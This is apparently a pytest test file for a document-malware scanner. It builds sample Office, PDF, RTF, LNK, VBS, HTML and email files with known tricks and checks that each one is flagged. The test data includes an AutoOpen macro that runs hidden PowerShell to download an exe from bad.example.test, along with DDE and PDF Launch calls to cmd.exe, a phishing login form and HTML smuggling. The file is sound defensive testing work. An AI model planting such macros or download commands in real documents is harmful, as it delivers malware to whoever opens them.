"""Documents, mails and scripts: the tricks are built here as harmless copies, the ordinary files must stay quiet."""
import io
import os
import struct
import zipfile
import zlib

import pytest

for _k, _v in {"DATABASE_URL": "sqlite://", "REDIS_URL": "redis://127.0.0.1:1/0", "SECRET_KEY": "test"}.items():
    os.environ.setdefault(_k, _v)

from app import cli
from app.services.static_analysis import documents, inspector


def ask(name, data):
    return documents.examine(name, data, inspector.identify(data))


def said(a):
    return " ".join(f["text"] for f in a["findings"])


def pack(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in files.items():
            z.writestr(n, d)
    return b.getvalue()


def squeeze(text: bytes) -> bytes:
    """Macro compression with literals only."""
    out = b"\x01"
    for i in range(0, len(text), 3000):
        piece = text[i:i + 3000]
        body = b"".join(b"\0" + piece[k:k + 8] for k in range(0, len(piece), 8))
        out += struct.pack("<H", 0xB000 | len(body) - 1) + body
    return out


def ole(streams: dict) -> bytes:
    """A container with every stream directly under the root; each stream fills at least 4096 bytes."""
    names, bodies = list(streams), [d.ljust(4096, b"\0") for d in streams.values()]
    need = (len(names) + 1 + 3) // 4
    fat, start, sector = [0xFFFFFFFD] + [i + 2 for i in range(need - 1)] + [0xFFFFFFFE], [], 1 + need
    for b in bodies:
        n = -(-len(b) // 512)
        start.append(sector)
        fat += [sector + i + 1 for i in range(n - 1)] + [0xFFFFFFFE]
        sector += n
    assert len(fat) <= 128
    head = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + b"\0" * 6 + struct.pack("<IIIIIIIII", 0, 1, 1, 0, 4096, 0xFFFFFFFE, 0, 0xFFFFFFFE, 0) + struct.pack("<I", 0) + b"\xff" * (4 * 108)

    def entry(name, kind, left, right, child, at, size):
        raw = name.encode("utf-16-le") + b"\0\0"
        return raw.ljust(64, b"\0") + struct.pack("<HBBIII", len(raw), kind, 1, left, right, child) + b"\0" * 36 + struct.pack("<IQ", at, size)

    no = 0xFFFFFFFF
    d = entry("Root Entry", 5, no, no, 1 if names else no, 0xFFFFFFFE, 0) + b"".join(entry(n, 2, no, i + 2 if i + 1 < len(names) else no, no, start[i], len(bodies[i])) for i, n in enumerate(names))
    return head + struct.pack(f"<{len(fat)}I", *fat).ljust(512, b"\xff") + d.ljust(512 * need, b"\0") + b"".join(b.ljust(-(-len(b) // 512) * 512, b"\0") for b in bodies)


def macro(text):
    return ole({"_VBA_PROJECT": b"x", "ThisDocument": b"junk" + squeeze(b'Attribute VB_Name = "ThisDocument"\r\n' + text.encode())})


def word(extra=None, body="Dear customer"):
    return pack({"[Content_Types].xml": "<Types/>", "word/document.xml": f'<w:document xmlns:w="http://schemas.openxmlformats.org/x"><w:t>{body}</w:t></w:document>', **(extra or {})})


BAD = 'Sub AutoOpen()\r\nCreateObject("WScript.Shell").Run "powershell -w hidden (New-Object Net.WebClient).DownloadFile(\'http://bad.example.test/a.exe\')"\r\nEnd Sub\r\n'


def test_the_macro_text_comes_back():
    text = b'Attribute VB_Name = "a"\r\n' + b"x = 1\r\n" * 900
    assert documents.unpack_vba(squeeze(text)) == text
    assert documents.unpack_vba(b"\x01\x19\xb0\x00abcdefgh\x00ijklmnop\x00qrstuv.") == b"abcdefghijklmnopqrstuv."
    assert documents.unpack_vba(bytes.fromhex("0103b0026120 45".replace(" ", "")))[:1] == b"a"  # damaged: what was read before
    assert documents.unpack_vba(b"") == b"" == documents.unpack_vba(b"\x02abc")


@pytest.mark.parametrize("name,data,words", [
    ("a.docm", word({"word/vbaProject.bin": macro(BAD)}), "starts by itself (AutoOpen)"),
    ("a.doc", macro(BAD), "starts programs"),
    ("a.docx", word({"word/_rels/settings.xml.rels": '<Relationships><Relationship Id="a" Type="http://x/attachedTemplate" Target="https://bad.example.test/t.dotm" TargetMode="External"/></Relationships>'}), "template from the internet"),
    ("a.docx", word(body='</w:t><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"</w:instrText><w:t>'), "(DDE)"),
    ("a.xls", ole({"Workbook": struct.pack("<HHIBB", 0x85, 9, 0, 1, 1) + b"\1\0A" + struct.pack("<HH", 0x0A, 0)}), "Excel 4 macro sheet that is hidden"),
    ("a.doc", ole({"Equation Native": b"x"}), "CVE-2017-11882"),
    ("a.pdf", b"%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction<</S/Launch/F(cmd.exe)>>>>endobj\n%%EOF", "starts another program or file: cmd.exe"),
    ("a.pdf", b"%PDF-1.4\n1 0 obj<</OpenAction 2 0 R>>endobj 2 0 obj<</S/J#61vaScript/JS(eval\\(unescape\\('%41'\\)\\))>>endobj\n%%EOF", "JavaScript that can start"),
    ("a.rtf", b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105000002000000" + b"Equation.3\0".hex().encode() + b"0000}}}", "Equation Editor"),
    ("a.lnk", b"L\0\0\0\x01\x14\x02\0" + b"\0" * 60 + "cmd.exe /c start http://bad.example.test".encode("utf-16-le"), "shortcut that runs"),
    ("a.vbs", b'x = "http://bad.example.test/a"\nCreateObject("WScript.Shell").Run "powershell iwr http://bad.example.test/a -OutFile b"', "starts programs"),
    ("login.html", b'<html><form action="https://bad.example.test/p"><input name=u><input type="password"></form></html>', "asks for a password and sends it to https://bad.example.test/p"),
    ("inv.html", b"<html><script>var b=new Blob([atob('" + b"QUJD" * 1500 + b"')]);a.href=URL.createObjectURL(b)</script></html>", "HTML smuggling"),
])
def test_known_tricks_say_do_not_open(name, data, words):
    a = ask(name, data)
    assert a["step"] == "block" and words in said(a), a


def letter(html="<p>Hello</p>", attach=(), head=""):
    from email.message import EmailMessage

    m = EmailMessage()
    m["From"], m["Subject"], m["To"] = "Bank <info@bank.example.com>", "Invoice", "you@firm.example"
    m.set_content("see attachment")
    m.add_alternative(html, subtype="html")
    for n, d in attach:
        m.add_attachment(d, maintype="application", subtype="octet-stream", filename=n)
    return head.encode() + b"Received: from x\r\n" + m.as_bytes()


def test_a_mail_is_read_with_its_attachments():
    a = ask("m.eml", letter(attach=[("invoice.zip", pack({"invoice.pdf.exe": b"MZ" + b"\0" * 100}))]))
    assert a["step"] == "block" and "It is a program" in said(a) and "m.eml › invoice.zip › invoice.pdf.exe" in {f["where"] for f in a["findings"]}
    assert a["mail"]["Subject"] == "Invoice" and a["mail"]["Attachments"] == "invoice.zip"
    a = ask("m.eml", letter('<a href="http://bad.example.test/x">www.bank.example.com</a>'))
    assert a["step"] == "block" and "shows www.bank.example.com but leads to bad.example.test" in said(a) and a["links"][0]["url"] == "http://bad.example.test/x"
    a = ask("m.eml", letter(head="Reply-To: thief@other.example.net\r\nAuthentication-Results: mx; spf=fail; dmarc=fail\r\n"))
    assert "an answer goes to thief@other.example.net" in said(a) and "DMARC fail" in said(a)


def test_ordinary_files_stay_quiet():
    mail = letter('<a href="https://www.bank.example.com/help">www.bank.example.com</a> <a href="https://bank.example.com/">Help</a>', [("report.docx", word())], "Authentication-Results: mx; spf=pass; dmarc=pass\r\n")
    pdf = b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj 2 0 obj<</Filter/FlateDecode/Length 9>>stream\n" + zlib.compress(b"BT (Hello) Tj ET") + b"\nendstream endobj 3 0 obj<</A<</S/URI/URI(https://example.com/a)>>>>endobj\n%%EOF"
    for n, d in (("a.docx", word()), ("m.eml", mail), ("a.pdf", pdf), ("a.html", b"<html><a href='https://example.com/x'>readme.md</a></html>"), ("a.txt", b"hello http://example.com"), ("a.rtf", b"{\\rtf1 Hello}")):
        a = ask(n, d)
        assert a["step"] == "quiet" and not a["unread"], (n, a["findings"], a["unread"])
        assert len(a["do_en"]) == len(a["do_ar"]) and a["label_ar"]


def test_what_could_not_be_read_is_never_quiet():
    assert ask("a.docx", ole({"EncryptedPackage": b"x"}))["step"] == "check"
    assert ask("a.7z", b"7z\xbc\xaf\x27\x1c" + b"\0" * 50)["step"] == "check"
    assert ask("a.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 40)["step"] == "check"
    assert ask("a.zip", b"PK\x03\x04" + b"\0" * 40)["step"] == "check"
    deep = b"MZ"
    for i in range(8):
        deep = pack({f"{i}.zip": deep})
    assert any("levels deep" in u["why"] for u in ask("a.zip", deep)["unread"])


def test_damaged_files_never_raise():
    import random

    rnd = random.Random(7)
    seeds = [("a.docm", word({"word/vbaProject.bin": macro(BAD)})), ("a.doc", macro(BAD)), ("m.eml", letter(attach=[("a.zip", pack({"a.js": b"x"}))])), ("a.pdf", b"%PDF-1.4\n1 0 obj<</OpenAction 2 0 R/JS(x)>>stream\nabc\nendstream\n%%EOF"),
             ("a.rtf", b"{\\rtf1{\\object{\\*\\objdata 01050000}}}"), ("a.one", b"\xe4\x52\x5c\x7b" + bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac") + b"\xff" * 30)]
    for n, d in seeds:
        for _ in range(60):
            b = bytearray(d)
            for _ in range(rnd.randint(1, 12)):
                b[rnd.randrange(len(b))] = rnd.randrange(256)
            assert ask(n, bytes(b[:rnd.randint(1, len(b))]))["step"] in documents.ANSWER


def test_window_command_and_word_report_give_the_same_answer(tmp_path, capsys):
    from fastapi.testclient import TestClient

    from app.main import app

    data = word({"word/vbaProject.bin": macro(BAD)})
    c = TestClient(app, base_url="http://127.0.0.1")
    j = c.post("/api/inspect", files={"file": ("bill.docm", data)}).json()
    assert j["answer"]["step"] == "block" and j["verdict"]["light"] == "grey" and j["verdict"]["percent"] is None and j["verdict"]["label"] == "Do not open it"
    r = c.post("/api/inspect/report", files={"file": ("bill.docm", data)})
    import docx

    d = docx.Document(io.BytesIO(r.content))
    text = " ".join(p.text for p in d.paragraphs) + " ".join(x.text for t in d.tables for row in t.rows for x in row.cells)
    assert "Do not open it" in text and "لا تفتحه" in text and "AutoOpen" in text and "http://bad.example.test" not in text
    (tmp_path / "bill.docm").write_bytes(data)
    (tmp_path / "a.docx").write_bytes(word())
    assert cli.main(["scan", str(tmp_path / "bill.docm")]) == 2 and "Do not open it" in capsys.readouterr().out
    assert cli.main(["scan", str(tmp_path / "a.docx"), "--lang", "ar"]) == 3 and "لم نجد شيئًا" in capsys.readouterr().out


def test_documents_in_an_archive_are_checked_too():
    from app.services.static_analysis import pipeline

    z = pack({"bill.docm": word({"word/vbaProject.bin": macro(BAD)})})
    st = pipeline.analyze("1", "a.zip", "zip", z)
    assert st["answer"]["step"] == "block" and "bill.docm" in st["answer"]["findings"][0]["where"]
